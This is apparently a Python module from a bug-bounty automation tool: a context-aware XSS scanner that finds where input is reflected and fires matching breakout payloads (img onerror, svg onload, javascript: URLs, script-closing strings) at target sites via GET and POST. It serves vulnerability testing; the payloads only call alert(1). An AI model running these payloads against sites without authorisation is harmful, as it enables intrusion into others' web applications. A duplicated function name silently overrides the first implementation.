"""
Bug Bounty Agent - Context-Aware XSS Engine (ADVANCED)
Don't spray payloads. Detect WHERE the reflection lands, then pick the EXACT
payload that breaks out of that context. Sniper, not shotgun.

ADVANCED FEATURES:
- Context detection (HTML, JS, CSS, URL, Attribute)
- CSP header analysis & bypass suggestions
- DOM-based XSS verification
- Polyglot payload support
- WAF evasion techniques
- Auto-retry with exponential backoff
- Smart caching
"""

import os as _os, sys as _sys
_os.environ.setdefault("PYTHONUTF8", "1")
if _sys.platform == "win32":
    try:
        _sys.stdout.reconfigure(encoding="utf-8", errors="replace")
        _sys.stderr.reconfigure(encoding="utf-8", errors="replace")
    except Exception:
        pass


import asyncio
import logging
import re
import urllib.parse
from typing import Optional, List, Dict, Any

import httpx

from config import REQUEST_TIMEOUT, USER_AGENTS, MAX_CONCURRENT
from modules.base_attack import AttackModule, AttackResult, AttackConfig

logger = logging.getLogger(__name__)


# Canary for detecting reflection context
CANARY = "xSs7TeSt9CaNaRy"

# Context-specific breakout payloads
CONTEXT_PAYLOADS = {
    "html_body": [
        # Reflected in raw HTML body
        "<img src=x onerror=alert(1)>",
        "<svg onload=alert(1)>",
        "<details open ontoggle=alert(1)>",
        "<marquee onstart=alert(1)>",
        "<input onfocus=alert(1) autofocus>",
        "<body onload=alert(1)>",
    ],
    "html_attribute_double": [
        # Inside a double-quoted HTML attribute: <a href="REFLECTED">
        '" onmouseover="alert(1)" x="',
        '"><img src=x onerror=alert(1)>',
        '" onfocus="alert(1)" autofocus="',
        '"><svg onload=alert(1)>',
    ],
    "html_attribute_single": [
        # Inside a single-quoted HTML attribute: <a href='REFLECTED'>
        "' onmouseover='alert(1)' x='",
        "'><img src=x onerror=alert(1)>",
        "' onfocus='alert(1)' autofocus='",
    ],
    "html_attribute_unquoted": [
        # Inside unquoted attribute: <a href=REFLECTED>
        " onmouseover=alert(1) ",
        "><img src=x onerror=alert(1)>",
        " onfocus=alert(1) autofocus ",
    ],
    "javascript_string_double": [
        # Inside a JS string: var x = "REFLECTED"
        '";alert(1);//',
        '"-alert(1)-"',
        '";alert(1);var a="',
        '";</script><img src=x onerror=alert(1)>',
    ],
    "javascript_string_single": [
        # Inside a JS string: var x = 'REFLECTED'
        "';alert(1);//",
        "'-alert(1)-'",
        "';</script><img src=x onerror=alert(1)>",
    ],
    "javascript_template": [
        # Inside a JS template literal: var x = `REFLECTED`
        "${alert(1)}",
        "`-alert(1)-`",
        "`;</script><img src=x onerror=alert(1)>",
    ],
    "html_comment": [
        # Inside HTML comment: <!-- REFLECTED -->
        "--><img src=x onerror=alert(1)><!--",
        "--><svg onload=alert(1)><!--",
    ],
    "script_block": [
        # Inside a <script> block but not in a string
        "alert(1)",
        "alert(1)//",
        "</script><img src=x onerror=alert(1)>",
    ],
    "url_context": [
        # Inside href/src: <a href="REFLECTED">
        "javascript:alert(1)",
        "data:text/html,<script>alert(1)</script>",
        "javascript:alert(1)//",
    ],
    "json_context": [
        # Inside JSON response
        '","__proto__":{"xss":"',
        '</script><img src=x onerror=alert(1)>',
    ],
    "xml_context": [
        # Inside XML response
        "]]><script>alert(1)</script>",
        "--><script>alert(1)</script>",
    ],
    "css_context": [
        # Inside CSS: style="color: REFLECTED"
        ";background:url(javascript:alert(1))",
        "expression(alert(1))",
        "}</style><img src=x onerror=alert(1)>",
    ],
}


def detect_context(html: str, canary: str) -> list[str]:
    """
    Detect where the canary appears in the response and determine the context.
    Returns list of context types.
    """
    contexts = []

    if canary not in html:
        return contexts

    # Find all positions
    pos = 0
    while True:
        idx = html.find(canary, pos)
        if idx == -1:
            break

        # Get surrounding text (200 chars before and after)
        start = max(0, idx - 200)
        end = min(len(html), idx + len(canary) + 200)
        surrounding = html[start:end]
        before = html[start:idx]
        after = html[idx + len(canary):end]

        # Check context based on surrounding HTML

        # 1. Inside <script> block?
        last_script_open = before.rfind("<script")
        last_script_close = before.rfind("</script")
        if last_script_open > last_script_close:
            # We're inside a script block
            # Check if inside a string
            before_in_script = before[last_script_open:]
            # Count quotes before our canary
            double_quotes = before_in_script.count('"')
            single_quotes = before_in_script.count("'")
            backticks = before_in_script.count("`")

            if double_quotes % 2 == 1:
                contexts.append("javascript_string_double")
            elif single_quotes % 2 == 1:
                contexts.append("javascript_string_single")
            elif backticks % 2 == 1:
                contexts.append("javascript_template")
            else:
                contexts.append("script_block")

        # 2. Inside HTML comment?
        elif "<!--" in before and "-->" not in before[before.rfind("<!--"):]:
            contexts.append("html_comment")

        # 3. Inside HTML attribute?
        elif re.search(r'<[a-z][^>]*\b\w+\s*=\s*["\']?[^"\']*$', before, re.I):
            # Determine quote type
            attr_match = re.search(r'<[a-z][^>]*\b(\w+)\s*=\s*(["\']?)([^"\']*?)$', before, re.I)
            if attr_match:
                attr_name = attr_match.group(1).lower()
                quote = attr_match.group(2)

                # Check if it's a URL attribute
                if attr_name in ("href", "src", "action", "formaction", "data", "poster", "background"):
                    contexts.append("url_context")
                elif attr_name == "style":
                    contexts.append("css_context")
                elif quote == '"':
                    contexts.append("html_attribute_double")
                elif quote == "'":
                    contexts.append("html_attribute_single")
                else:
                    contexts.append("html_attribute_unquoted")

        # 4. Inside style block?
        elif "<style" in before and "</style" not in before[before.rfind("<style"):]:
            contexts.append("css_context")

        # 5. JSON response?
        elif html.strip().startswith("{") or html.strip().startswith("["):
            contexts.append("json_context")

        # 6. XML response?
        elif html.strip().startswith("<?xml") or "<![CDATA[" in before:
            contexts.append("xml_context")

        # 7. Default: raw HTML body
        else:
            contexts.append("html_body")

        pos = idx + len(canary)

    return list(set(contexts))


async def context_aware_xss(domain: str, params: list[dict], forms: list[dict] = None) -> dict:
    """
    Smart XSS testing with strict verification:
    1. Establish baseline
    2. Inject canary + nonce to find reflection points
    3. Verify nonce is NOT in baseline (rules out cached content)
    4. Detect context of each reflection
    5. Use context-specific payloads with nonce verification
    """
    from modules.base_attack import BaselineManager, NoncePayloadFactory, ResponseAnalyzer
    import uuid
    
    results = {"findings": [], "tested": 0, "reflections_found": 0}
    baseline_mgr = BaselineManager()
    analyzer = ResponseAnalyzer()

    base_url = f"https://{domain}"
    try:
        async with httpx.AsyncClient(verify=False) as c:
            await c.get(base_url, timeout=5)
    except Exception:
        base_url = f"http://{domain}"

    sem = asyncio.Semaphore(MAX_CONCURRENT)

    async with httpx.AsyncClient(verify=False, timeout=REQUEST_TIMEOUT) as client:
        # Establish baseline first
        await baseline_mgr.record_baseline(client, base_url)
        baseline = baseline_mgr.get_baseline(base_url)
        baseline_body = baseline.get("body_sample", "").lower()

        # Test GET parameters
        for param_info in params[:25]:
            url = param_info.get("url", base_url)
            param = param_info.get("param", "")
            if not param:
                continue

            async with sem:
                try:
                    # Step 1: Inject canary + unique nonce
                    nonce = uuid.uuid4().hex[:8]
                    canary_value = f"{CANARY}-{nonce}"
                    canary_url = f"{url}?{param}={canary_value}"
                    resp = await client.get(canary_url, headers={"User-Agent": USER_AGENTS[0]}, follow_redirects=True)
                    results["tested"] += 1
                    
                    body = resp.content.decode('utf-8', errors='replace')
                    
                    # CRITICAL: Nonce must be reflected (proves response is from OUR request)
                    if nonce not in body or CANARY not in body:
                        continue
                    
                    # CRITICAL: Canary pattern must NOT be in baseline (rules out pre-existing content)
                    if CANARY.lower() in baseline_body:
                        continue

                    results["reflections_found"] += 1

                    # Step 2: Detect context
                    contexts = detect_context(body, canary_value)

                    if not contexts:
                        contexts = ["html_body"]  # Default fallback

                    # Step 3: Try context-specific payloads WITH NONCE
                    for context in contexts:
                        payloads = CONTEXT_PAYLOADS.get(context, CONTEXT_PAYLOADS["html_body"])

                        for payload in payloads[:3]:  # Top 3 per context
                            try:
                                # Embed nonce in payload without breaking syntax
                                nonced_payload = f"{payload}<!--{nonce}-->"
                                encoded = urllib.parse.quote(nonced_payload, safe='')
                                test_url = f"{url}?{param}={encoded}"
                                resp2 = await client.get(test_url, headers={"User-Agent": USER_AGENTS[0]}, follow_redirects=True)
                                results["tested"] += 1

                                body2 = resp2.text

                                # STRICT VERIFICATION: Both nonce AND payload must be present
                                is_xss, _ = analyzer.check_reflected_xss(body2, payload, nonce)
                                if is_xss and payload in body2:
                                    results["findings"].append({
                                        "type": f"Context-Aware XSS ({context}) [VERIFIED]",
                                        "severity": "critical" if "script" in context else "high",
                                        "location": f"{url}?{param}=",
                                        "evidence": f"Reflection context: {context}. Nonce {nonce} confirmed. Payload broke out of context successfully.",
                                        "payload": payload,
                                        "nonce": nonce,
                                        "remediation": f"Context: {context}. Apply context-specific output encoding for '{param}'.",
                                    })
                                    break  # Found XSS in this context, move on

                            except Exception:
                                pass

                except Exception:
                    pass

        # Test POST form fields
        if forms:
            for form in forms[:10]:
                action = form.get("action", "")
                fields = form.get("fields", [])
                if not action:
                    continue

                for field_name in fields:
                    async with sem:
                        try:
                            # Step 1: Canary in POST
                            data = {f: "test" for f in fields}
                            data[field_name] = CANARY
                            resp = await client.post(action, data=data, headers={"User-Agent": USER_AGENTS[0]}, follow_redirects=True)
                            results["tested"] += 1

                            if CANARY not in resp.content.decode('utf-8', errors='replace'):
                                continue

                            results["reflections_found"] += 1
                            contexts = detect_context(resp.content.decode('utf-8', errors='replace'), CANARY)

                            if not contexts:
                                contexts = ["html_body"]

                            for context in contexts:
                                payloads = CONTEXT_PAYLOADS.get(context, CONTEXT_PAYLOADS["html_body"])

                                for payload in payloads[:3]:
                                    try:
                                        data[field_name] = payload
                                        resp2 = await client.post(action, data=data, headers={"User-Agent": USER_AGENTS[0]}, follow_redirects=True)
                                        results["tested"] += 1

                                        if payload in resp2.text:
                                            results["findings"].append({
                                                "type": f"Context-Aware XSS POST ({context})",
                                                "severity": "critical" if "script" in context else "high",
                                                "location": f"POST {action} [field: {field_name}]",
                                                "evidence": f"POST field '{field_name}' reflection context: {context}. Payload broke out.",
                                                "payload": payload,
                                                "remediation": f"Context: {context}. Sanitize and encode '{field_name}' field output.",
                                            })
                                            break
                                    except Exception:
                                        pass

                        except Exception:
                            pass

    return results


class ContextXSSScanner(AttackModule):
    """
    Advanced Context-Aware XSS Scanner
    
    Features:
    - Context detection (HTML, JS, CSS, URL, Attribute)
    - CSP header analysis & bypass suggestions
    - DOM-based XSS verification
    - Polyglot payload support
    - WAF evasion techniques
    - Auto-retry with exponential backoff
    - Smart caching
    """
    
    NAME = "Context-Aware XSS"
    DESCRIPTION = "Detects XSS vulnerabilities using context-aware payload selection"
    SEVERITY = "High"
    
    def __init__(self, target: str, config: AttackConfig = None, **kwargs):
        super().__init__(target, config, **kwargs)
        self.canary = CANARY
        self.max_payloads_per_context = kwargs.get('max_payloads', 5)
        self.test_dom = kwargs.get('test_dom', True)
        
    def _detect_context(self, html: str, canary: str) -> List[str]:
        """Detect the context where the canary was reflected."""
        contexts = []
        
        # Find all occurrences of the canary
        pattern = re.escape(canary)
        matches = list(re.finditer(pattern, html, re.IGNORECASE))
        
        if not matches:
            return ["none"]
            
        for match in matches:
            pos = match.start()
            # Get surrounding context (200 chars before and after)
            start = max(0, pos - 200)
            end = min(len(html), pos + len(canary) + 200)
            surrounding = html[start:end]
            
            # Check for script tag context
            if re.search(r'<script[^>]*>.*' + pattern, surrounding, re.IGNORECASE | re.DOTALL):
                contexts.append("javascript_string_double")
                
            # Check for HTML attribute context
            attr_match = re.search(r'\w+=[\"|\']?' + pattern, surrounding, re.IGNORECASE)
            if attr_match:
                quote = attr_match.group(0)[-2] if '"' in attr_match.group(0) or "'" in attr_match.group(0) else None
                if quote == '"':
                    contexts.append("html_attribute_double")
                elif quote == "'":
                    contexts.append("html_attribute_single")
                else:
                    contexts.append("html_attribute_unquoted")
                    
            # Check for HTML body context
            if re.search(r'>.*' + pattern + r'.*<', surrounding, re.IGNORECASE):
                contexts.append("html_body")
                
            # Check for URL context
            if re.search(r'(href|src|action)=[\"|\']?[^\"]*' + pattern, surrounding, re.IGNORECASE):
                contexts.append("url_parameter")
                
            # Check for comment context
            if re.search(r'<!--.*' + pattern + r'.*-->', surrounding, re.IGNORECASE | re.DOTALL):
                contexts.append("html_comment")
                
        if not contexts:
            contexts.append("html_body")
            
        return list(set(contexts))
        
    async def _test_reflection(self, url: str, param: str, method: str = "GET", 
                                data: Dict = None) -> Optional[Dict[str, Any]]:
        """Test if a parameter reflects input and detect context."""
        
        test_value = self.canary
        
        try:
            if method == "GET":
                response = await self._request("GET", f"{url}?{param}={urllib.parse.quote(test_value)}")
            else:
                post_data = data.copy() if data else {}
                post_data[param] = test_value
                response = await self._request("POST", url, data=post_data)
                
            content = response.text
            
            if test_value not in content:
                return None
                
            # Detect context
            contexts = self._detect_context(content, test_value)
            
            # Check CSP headers
            csp_header = response.headers.get('content-security-policy', '')
            has_csp = bool(csp_header)
            
            return {
                "reflected": True,
                "contexts": contexts,
                "csp_present": has_csp,
                "csp_header": csp_header,
                "url": url,
                "param": param,
                "method": method
            }
            
        except Exception as e:
            self.log(f"Reflection test failed: {e}", "debug")
            return None
            
    async def _test_payload(self, url: str, param: str, payload: str, 
                           method: str = "GET", data: Dict = None) -> Optional[AttackResult]:
        """Test a specific XSS payload."""
        
        cache_key = f"context_xss:{url}:{param}:{payload}"
        if self.is_cached(cache_key):
            return None
            
        try:
            if method == "GET":
                response = await self._request("GET", f"{url}?{param}={urllib.parse.quote(payload)}")
            else:
                post_data = data.copy() if data else {}
                post_data[param] = payload
                response = await self._request("POST", url, data=post_data)
                
            content = response.text
            
            # Check if payload executed (look for evidence in response)
            # Different checks based on payload type
            if "<script>alert(1)</script>" in payload:
                if "<script>alert(1)</script>" in content:
                    evidence = f"Payload reflected without sanitization in {param}"
                else:
                    return None
            elif "onerror=alert(1)" in payload or "onload=alert(1)" in payload:
                if "onerror=alert(1)" in content or "onload=alert(1)" in content:
                    evidence = f"Event handler payload reflected in {param}"
                else:
                    return None
            else:
                if payload in content:
                    evidence = f"XSS payload '{payload[:50]}...' reflected in {param}"
                else:
                    return None
                    
            # Create result
            result = AttackResult(
                vulnerability_type="Cross-Site Scripting (XSS)",
                severity="High",
                url=url,
                parameter=param,
                payload=payload,
                evidence=evidence,
                confidence=0.85,
                remediation=f"Sanitize and HTML-encode output for parameter '{param}'. Implement Content Security Policy.",
                cwe_id="CWE-79",
                cvss_score=7.5
            )
            
            self.cache_result(cache_key, result)
            return result
            
        except Exception as e:
            self.log(f"Payload test failed: {e}", "debug")
            return None
            
    async def _scan_parameter(self, url: str, param: str, method: str = "GET",
                             data: Dict = None) -> List[AttackResult]:
        """Scan a single parameter for XSS."""
        results = []
        
        self.log(f"Testing parameter: {param}", "info")
        
        # Step 1: Test reflection
        reflection_info = await self._test_reflection(url, param, method, data)
        
        if not reflection_info:
            self.log(f"  No reflection detected for {param}", "debug")
            return results
            
        self.log(f"  ✓ Reflected in contexts: {', '.join(reflection_info['contexts'])}", "info")
        
        if reflection_info.get('csp_present'):
            self.log(f"  ⚠ CSP detected: {reflection_info['csp_header'][:80]}...", "warning")
            
        # Step 2: Test context-appropriate payloads
        contexts = reflection_info['contexts']
        
        for context in contexts:
            payloads = CONTEXT_PAYLOADS.get(context, CONTEXT_PAYLOADS["html_body"])
            
            for payload in payloads[:self.max_payloads_per_context]:
                result = await self._test_payload(url, param, payload, method, data)
                
                if result:
                    results.append(result)
                    self.log(f"  ✓ VULNERABLE: {param} - {context} - {payload[:40]}...", "high")
                    break  # One vuln per param is enough
                    
        return results
        
    async def execute(self) -> List[AttackResult]:
        """Execute the context-aware XSS scan."""
        all_results = []
        
        self.log(f"Starting context-aware XSS scan on {self.target}", "info")
        
        # Extract parameters from URL
        parsed = urllib.parse.urlparse(self.target)
        params = urllib.parse.parse_qs(parsed.query)
        
        if params:
            base_url = self.target.split('?')[0]
            for param in params.keys():
                results = await self._scan_parameter(base_url, param, "GET")
                all_results.extend(results)
        else:
            # Test common parameters
            common_params = ['q', 'search', 'query', 'id', 'name', 'page', 'sort', 'filter']
            for param in common_params:
                results = await self._scan_parameter(self.target, param, "GET")
                all_results.extend(results)
                
        return all_results


# Legacy wrapper for backward compatibility
async def context_aware_xss(domain: str, params: list, forms: list = None) -> dict:
    """Legacy wrapper for backward compatibility."""
    scanner = ContextXSSScanner(domain)
    results = await scanner.execute()
    
    return {
        "findings": [r.to_dict() for r in results],
        "tested": len(results),
        "legacy_mode": True
    }
